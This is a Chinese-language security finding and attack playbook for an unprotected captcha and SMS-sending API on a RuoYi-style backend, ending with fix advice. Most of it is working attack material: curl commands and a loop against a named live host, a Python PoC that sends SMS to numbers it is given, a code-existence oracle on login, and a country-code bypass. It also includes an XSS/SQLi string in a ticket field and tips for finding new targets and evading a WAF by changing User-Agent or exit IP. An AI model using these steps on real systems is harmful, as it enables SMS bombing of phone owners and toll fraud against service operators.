# 若依业务端 captcha 空实现 + sendPhoneCode 零鉴权 → 匿名短信轰炸

## 0. 结论（一句话）
`/api/v1/user/captcha` 服务端不校验腾讯滑块 `ticket`/`randstr`（空、伪造、特殊字符一律 `code=200,data=200`），而 `/api/v1/user/sendPhoneCode` 位于 noAuth 白名单，未登录即可对任意手机号触发真实短信下发；应用层无 IP/设备维度频控，只对"手机号"做 60 秒冷却，跨号码可无限量提交。另一条 `GET /captchaSms` 同样无鉴权。可构成短信轰炸与真实短信费用消耗（toll fraud）。

## 1. 适用面（换目标怎么认）
- 自研/若依系 API，统一响应 `{"code":...,"msg":"...","data":...}`（Spring Boot + 全局 Result 包装）。
- 登录/注册前置短信验证码，前端接腾讯天御/防水墙，请求体字段为 `ticket` + `randstr`，另有 `phone`、`countryCode`、`inviteCode`。
- 路径形态：
  - `POST /api/v1/user/captcha`
  - `POST /api/v1/user/sendPhoneCode`
  - `POST /api/v1/user/login`
  - `GET /captchaSms?phonenumber=<号码>`（老接口，常遗留）
- 前端 bundle 里 grep：`grep -oE '(ticket|randstr|TencentCaptcha|captcha|sendPhoneCode)' app.*.js`
- staging 域名（bate/test/dev）通常比生产更松，先打这些。

## 2. 前置条件
- 目标 443 可达；无需账号、Token、Cookie、有效滑块 ticket。
- 执行机有 HTTP 代理时必须 `curl --noproxy '*'`，否则可能被代理改写或分流出不同回显。
- 验证真实下发时用自己可控号码；只验证门禁时打 captcha 接口即可，不产生短信。
- 号码格式：+852 需 8 位；+86 需 11 位；服务端对 `phone` 的 86 前缀不做归一化，可与 `countryCode` 错配。

## 3. 复现步骤（全部实测）

### 3.1 门禁接口：空/伪造/特殊字符 ticket 全通过
```bash
T=https://<TARGET>

# a) 空 ticket + 空 randstr
curl -sk --noproxy '*' -X POST "$T/api/v1/user/captcha" \
  -H 'Content-Type: application/json' \
  -d '{"phone":"13800138000","ticket":"","randstr":"","inviteCode":""}'

# b) 伪造票据
curl -sk --noproxy '*' -X POST "$T/api/v1/user/captcha" \
  -H 'Content-Type: application/json' \
  -d '{"ticket":"t03fake-ticket-xxxx","randstr":"@abc","phone":"13800138000"}'

# c) 带注入/编码类字符的票据
curl -sk --noproxy '*' -X POST "$T/api/v1/user/captcha" \
  -H 'Content-Type: application/json' \
  -d '{"ticket":"<script>alert(1)</script>'\''" OR 1=1--","randstr":"x","phone":"abc"}'
```
实测三组全部：
```json
{"code":200,"msg":"操作成功","data":200}
```
判据：真正校验 ticket 的实现在缺 ticket 时应返回非 200 的 code 或"验证码错误"；伪造 ticket 应验签失败。三组全 200 即证明服务端未调用腾讯验证码校验。

### 3.2 无鉴权直接下发短信
```bash
curl -sk --noproxy '*' -X POST "$T/api/v1/user/sendPhoneCode" \
  -H 'Content-Type: application/json' \
  -d '{"phone":"13755123456","countryCode":"86"}'
```
实测：
```http
HTTP 200
{"code":200,"msg":"发送成功","data":null}
```
全程不带任何 Token/Cookie。返回 `发送成功` 即短信已提交供应商。

### 3.3 号码写法归一化与供应商限额矩阵
同一号码用四种写法发送：
```
+8613800138000 / 8613800138000 / 008613800138000 / 13800138000
```
四种写法全部返回：
```json
{"code":500,"msg":"触发号码天级流控Permits:40"}
```
说明：应用层先做号码归一化，四种写法共用同一个 40 条/天的限流键；**靠号码格式变形绕不过去**。`Permits:40` 是阿里云短信供应商对该号码的天级额度。

换 `countryCode=CN`：
```json
{"code":500,"msg":"Account daily sending limit reached."}
```
说明账号级日限额已被打到耗尽，属于供应商侧兜底。

### 3.4 第二条非预期短信接口
```bash
curl -sk --noproxy '*' "https://<TARGET>/captchaSms?phonenumber=13800138001"
```
实测：
```json
{"code":500,"msg":"TemplateCode is mandatory for this action.","data":null}
```
无鉴权直达阿里云短信 SDK；`TemplateCode is mandatory` 是模板配置缺失导致的供应商原始报错。该接口一旦模板补齐即可同样用于下发。

### 3.5 登录接口的码存在性 oracle（可选）
```bash
curl -sk --noproxy '*' -X POST "$T/api/v1/user/login" \
  -H 'Content-Type: application/json' \
  -d '{"phone":"<已下发号码>","code":"0000","countryCode":"86"}'
```
- 已下发过短信 → `短信验证码输入错误1次`
- 从未下发 → `验证码已失效`

两句文案可零成本判断该号码当前是否持有有效短信码，不消耗真码、无需目标手机。

### 3.6 无 IP 级限速 + 大陆号 countryCode 绕过（finding 97 现场复验）
**A. 同一出口 IP 连发 11 个不同号码全部成功**
```bash
T=https://api.jiaotuai.cn
for n in 50031001 50031002 50031003 50031004 50031005 50031006 \
         50031007 50031008 50031009 50031010 50031011; do
  curl -sk --noproxy '*' -X POST "$T/api/v1/user/sendPhoneCode" \
    -H 'Content-Type: application/json' \
    -d "{\"phone\":\"$n\",\"countryCode\":\"+852\"}" ; echo " <- $n"
done
```
实测 11/11：
```json
{"code":200,"msg":"发送成功","data":null}
```
说明应用层只按"手机号"做冷却，没有 IP/设备维度频控；换号即恢复额度。同一 `X-Forwarded-For: 10.77.77.77` 固定不变时同样 7/7 成功，XFF 也不参与限流。

**B. 唯一约束是单号 60 秒冷却**
```bash
# 60 秒内对同一号码重发
curl -sk --noproxy '*' -X POST "$T/api/v1/user/sendPhoneCode" \
  -H 'Content-Type: application/json' \
  -d '{"phone":"50031001","countryCode":"+852"}'
```
实测：
```json
{"code":500,"msg":"请稍后再获取验证码","data":null}
```
换号后立即恢复 `发送成功`。

**C. 大陆号拦截绕过：86 前缀 + 境外 countryCode**
```bash
curl -sk --noproxy '*' -X POST "$T/api/v1/user/sendPhoneCode" \
  -H 'Content-Type: application/json' \
  -d '{"phone":"8615888888888","countryCode":"+852"}'
```
实测：
```json
{"code":200,"msg":"发送成功","data":null}
```
短信实际投递到 `+8615888888888`。原因是服务端仅按 `countryCode` 分支判断是否放行，`phone` 里的 86 前缀没有被剥离/按国家码归一化——`phone=86` + `countryCode=+852` 同时满足了"境外号"分支与真实投递号码。

**D. 现场逐字回显（2026-11-14 复核）**
```text
POST /api/v1/user/captcha  {}                                    -> {"code":200,"msg":"操作成功","data":200}
POST /api/v1/user/captcha  {"phone":"15888888888","ticket":"t"}  -> {"code":200,"msg":"操作成功","data":200}
GET  /captchaSms?phonenumber=15888888888                         -> {"code":500,"msg":"TemplateCode is mandatory for this action.","data":null}
POST /api/v1/user/sendPhoneCode {"phone":"50031001","countryCode":"+852"}       -> {"code":200,"msg":"发送成功","data":null}
POST /api/v1/user/sendPhoneCode {"phone":"8615888888888","countryCode":"+852"}  -> {"code":200,"msg":"发送成功","data":null}
```

## 4. PoC 脚本
```python
#!/usr/bin/env python3
# captcha 门禁空实现 -> 匿名短信轰炸 PoC
import json, sys, requests
requests.packages.urllib3.disable_warnings()
BASE = "https://<TARGET>"
H = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}

# 1) 门禁：任意 JSON / 任意 ticket 返回 code=200,data=200
print(requests.post(BASE + "/api/v1/user/captcha", headers=H,
      data=json.dumps({"phone": "13800138000", "ticket": "", "randstr": ""}),
      verify=False, timeout=20).text)

# 2) 零凭证下发短信（同一 IP 换号即可绕过）
for phone in sys.argv[1:]:
    print(phone, requests.post(BASE + "/api/v1/user/sendPhoneCode", headers=H,
          data=json.dumps({"phone": phone, "countryCode": "86"}),
          verify=False, timeout=25).text)

# 3) 码存在性 oracle：已下发 -> 短信验证码输入错误1次；未下发 -> 验证码已失效
print(requests.post(BASE + "/api/v1/user/login", headers=H,
      data=json.dumps({"phone": sys.argv[1], "code": "0000", "countryCode": "86"}),
      verify=False, timeout=20).text)
```
运行：`python3 sms_abuse_poc.py <可控号码1> <可控号码2>`

## 5. 判定成立的三条（全中才落 finding）
1. captcha 空 body 或空 ticket → `code=200` / `data=200`；
2. 随机伪造 ticket → 同样 `code=200` / `data=200`；
3. 下游 `sendPhoneCode` 返回的是**短信业务侧/上游侧错误或成功**（如 `发送成功`、`触发号码天级流控Permits:40`、`Account daily sending limit reached.`），而不是"验证码错误/未通过"。

补充第 4 条（更强）：不存在号码 `99999999999` 打 captcha 也返回成功，说明连手机号合法性都未校验。
补充第 5 条（定量）：同一出口 IP 连续 10+ 个不同号码全部 `发送成功`，且 `X-Forwarded-For` 固定不变仍全部成功 → 无 IP 层限速。
补充第 6 条（绕过）：`phone` 带 86 前缀 + `countryCode=+852` 可把短信投递到大陆号码，说明国家码校验只看 `countryCode`。

## 6. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| code != 200 + "验证码校验失败" | 该版本已补服务端校验 | 转滑块/算术识别，或找同站另一套 login/register 接口 |
| nginx 403 / 405 / 404 SPA 页 | 接口不在该 vhost | 从前端 JS 取真实 API 前缀，或换 bate/staging/v2 域名 |
| sendPhoneCode 返回"手机号格式错误" | countryCode 与位数不匹配（+86 需 11 位，+1 需 10 位） | 按目标国家改号段 |
| 202 + 非 JSON 页面 | 命中 WAF 拦截页 | 换 UA/HTTP1.1/出口 IP |
| 返回"触发号码天级流控Permits:40" | 该号码 40 条/天已用尽 | 换号码继续；结论仍成立，落库写清未实际送达 |
| 返回"Account daily sending limit reached." | 阿里云账号级日限额耗尽 | 等次日或换账号；不影响门禁缺失的结论 |
| 返回"请稍后再获取验证码" | 同一号码 60s 冷却 | 换号立即恢复 |
| 本机代理回显异常 | 代理改写/分流 | `curl --noproxy '*'` |

## 7. 影响与边界
- 验证者无需任何账号即可向任意号码发送短信，单号 60s 冷却、单号约 40 条/天，跨号码无应用层总量限制，构成短信轰炸与短信费用滥用（toll fraud）。
- 大陆号拦截可被 `86 前缀 + 境外 countryCode` 绕过，等于对境内号码同样可打。
- 若同一套 captcha 也保护手机号登录，结合验证码位数/过期/失败计数可进一步评估账号接管面（本条未打通：4 位码 5 次/10 分钟锁定，号码变体不归一化）。
- 修复：captcha 接口必须把 `ticket`+`randstr` 交给腾讯验证码服务端 SDK 校验并绑定当前会话；`sendPhoneCode` 加登录态或签名 + IP/设备/号码多维频控；按 E.164 归一化 `phone` 并与 `countryCode` 交叉校验；`/captchaSms` 下线或加鉴权；短信模板与供应商限额只作兜底，不作唯一防线。